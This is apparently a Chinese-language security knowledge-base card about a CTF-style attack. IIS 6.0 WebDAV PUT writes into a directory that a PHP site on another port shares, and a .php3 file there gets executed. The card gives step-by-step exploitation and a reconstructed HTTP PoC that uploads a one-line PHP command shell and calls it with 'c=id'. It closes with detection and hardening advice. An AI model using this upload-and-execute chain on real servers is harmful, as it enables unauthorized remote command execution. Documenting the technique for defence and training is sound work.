---
id: web-dotnet-iis-put-shared-dir-cross-port-php3-getshell
title: IIS 6.0 WebDAV PUT 写入与另一端口 PHP 站点共用的目录：.php 不解析而 .php3 被 PHP 解析 getshell
type: scenario
domain: web
path: web/dotnet/iis
technique: iis-webdav-put-shared-dir-cross-port-php3-parse-getshell
tags:
- iis
- webdav
- put
- php
- php3
- shared-directory
- getshell
cve: []
severity: high
confidence: low
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1506
  verified_at: '2026-12-22T05:07:48+08:00'
  notes: 已对照原文核对：80 端口 IIS6.0 目录浏览 + IIS PUT、88 端口 PHP 站点与 80 共用图片目录、上传 .php 不解析而 .php3 解析 getshell 与原文一致；产品名已泛化为“一套 PHP 站点”，卡内无比赛/题目名；dedup 与 IIS WebDAV PUT+MOVE 卡（likely_duplicate）判为不同利用链（共用目录+另一端口 PHP 解析 .php3，无 MOVE），append_scenario 理由成立；未本地复现。
url: /docs/web/dotnet/iis/web-dotnet-iis-put-shared-dir-cross-port-php3-getshell/
draft: false
kb_aliases:
- IIS PUT 共用目录 php3
- 双端口共用目录 getshell
- IIS PUT 跨端口解析
- IIS6 PUT php3
---

## 一句话结论

同一服务器两个端口（原文 80 为 IIS 6.0，88 为一套 PHP 站点）指向/共用同一份文件目录时：攻击者用 80 的 IIS WebDAV `PUT` 写入文件（IIS 自身不解析 PHP），再通过 88 的 PHP 站点访问该文件；原文现象是 `.php` 不解析，把文件写成 `.php3` 即被 PHP 引擎解析执行，从而 getshell。

## 原理

- IIS 6.0 启用 WebDAV 时支持 `PUT` 写入任意文件（返回 201），但 IIS 只按自己的脚本映射解析（如 .asp/.aspx），`.php` 不会执行。
- 原文明言：80 端口目录里看到的图片实际和 88 端口（一套 PHP 社区程序）是同一份文件 → 通过 80 PUT 上传的文件在 88 也能访问。
- 原文现象：在 88 上访问该文件时 `.php` 不解析，而 `.php3` 被 PHP 解析 → 上传 `shell.php3` 并通过 88 端口访问即执行 WebShell。
- 关键条件：两个服务共用一个文件目录（同一物理路径），形成“A 服务可写（IIS PUT）、B 服务可解析（PHP .php3）”的错位；原文未说明 88 端口服务器类型与解析配置差异。

## 触发条件

- IIS 6.0（或类似 Web 服务器）启用 WebDAV 且站点目录可写（PUT 可行）。
- 同机另有服务/端口指向同一目录（共享存储），且该服务对某一 PHP 扩展名（原文为 `.php3`）有解析。
- 上传的 `.php3` 可通过该服务端口访问到。

## 利用步骤

1. 端口扫描发现 80/88；80 确认 IIS 6.0 并存在目录浏览，88 确认 PHP 站点。
2. 对 80 发 OPTIONS/PUT 验证 WebDAV 可写，PUT 小文件确认 201。
3. 探测跨端口访问：80 上已有图片在 88 可访问 → 推断共用同一目录。
4. PUT 写入 `shell.php3`（PHP WebShell 内容），再访问 `http://<target>:88/.../shell.php3` 确认解析执行。
5. 通过 WebShell 执行命令并继续取 flag。

## PoC

```http
# 1) 向 80 的 IIS 写入 PHP3 WebShell
PUT /uploads/shell.php3 HTTP/1.1
Host: <target>:80

<?php system($_GET['c']); ?>
```

```http
# 2) 通过 88 的 PHP 站点访问
GET /uploads/shell.php3?c=id HTTP/1.1
Host: <target>:88
```

（原文未给出具体路径与 shell 内容，此 PoC 为按描述重构）

## 变体与关联

- 关联 [[web-dotnet-iis-webdav-put-move-webshell]]：同机 IIS WebDAV PUT + MOVE 改后缀到 .asp 的经典方式；本卡是“共用目录 + 另一端口 PHP 解析 .php3”的跨服务版本。
- 关联 [[web-dotnet-iis-asp-cms-backup-bkfolder-create-asp-dir-iis6-parsing-webshell]]：IIS6 解析与目录相关变体。
- 关联 [[web-dotnet-iis-upload-dir-accesspolicy-override]]：IIS 上传目录权限问题。
- 变体：php2/php3/php5/phtml 等旧扩展映射；上传到被另一站点共享的 uploads/图片目录从而被解析。

## 检测与防御

- 禁用 IIS WebDAV（删除 WebDAV 模块/关闭 PUT）；站点目录设只读，分离上传目录与脚本目录。
- 不要让多个端口/服务（尤其混合 IIS+PHP）共用同一可写目录；上传目录禁用脚本执行（PHP engine off、IIS 请求筛选拒绝可执行后缀）。
- 检测：IIS 日志中出现 PUT 方法；多端口对同一文件的访问；上传目录新增 .php3/.phtml 等文件。
